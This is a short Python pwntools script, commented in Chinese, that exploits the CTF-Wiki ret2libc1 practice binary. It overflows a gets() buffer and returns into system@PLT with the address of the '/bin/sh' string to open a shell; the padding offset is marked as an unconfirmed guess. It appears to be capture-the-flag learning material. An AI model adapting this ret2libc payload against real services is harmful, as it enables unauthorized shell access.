#!/usr/bin/env python3
"""
ret2libc1 — 调用 libc 中的 system() 函数（已有 /bin/sh 字符串）
===========================================================
程序：CTF-Wiki 提供的 ret2libc1（32 位 i386 ELF）

漏洞：main() 中 gets() 栈溢出。
利用：程序已导入 system@PLT，且 .rodata 有 "/bin/sh" 字符串

实际分析结果（macOS ELF 解析）：
  - system@PLT = 0x8048460
  - "/bin/sh"  = 0x8048720 (.rodata)

IA-32 cdecl 调用约定：
  栈布局：[填充] [saved_ebp] [返回地址] [fake_ret] [arg1]
"""

from pwn import *

BINARY = './binaries/ret2libc1'

def exploit(debug=False):
    # 实际地址
    system_plt = 0x8048460
    bin_sh_str = 0x8048720
    
    # 偏移量（待 GDB 确认）
    offset = 0x68  # 假设值
    
    payload = flat(
        b'A' * offset,
        system_plt,
        0xdeadbeef,     # fake return address
        bin_sh_str
    )
    
    log.info(f"system@PLT:  {hex(system_plt)}")
    log.info(f"/bin/sh str: {hex(bin_sh_str)}")
    
    if debug:
        p = gdb.debug(BINARY, 'b main\ncontinue')
    else:
        p = process(BINARY)
    
    p.sendline(payload)
    p.interactive()

if __name__ == '__main__':
    import sys
    exploit(debug=('--debug' in sys.argv))
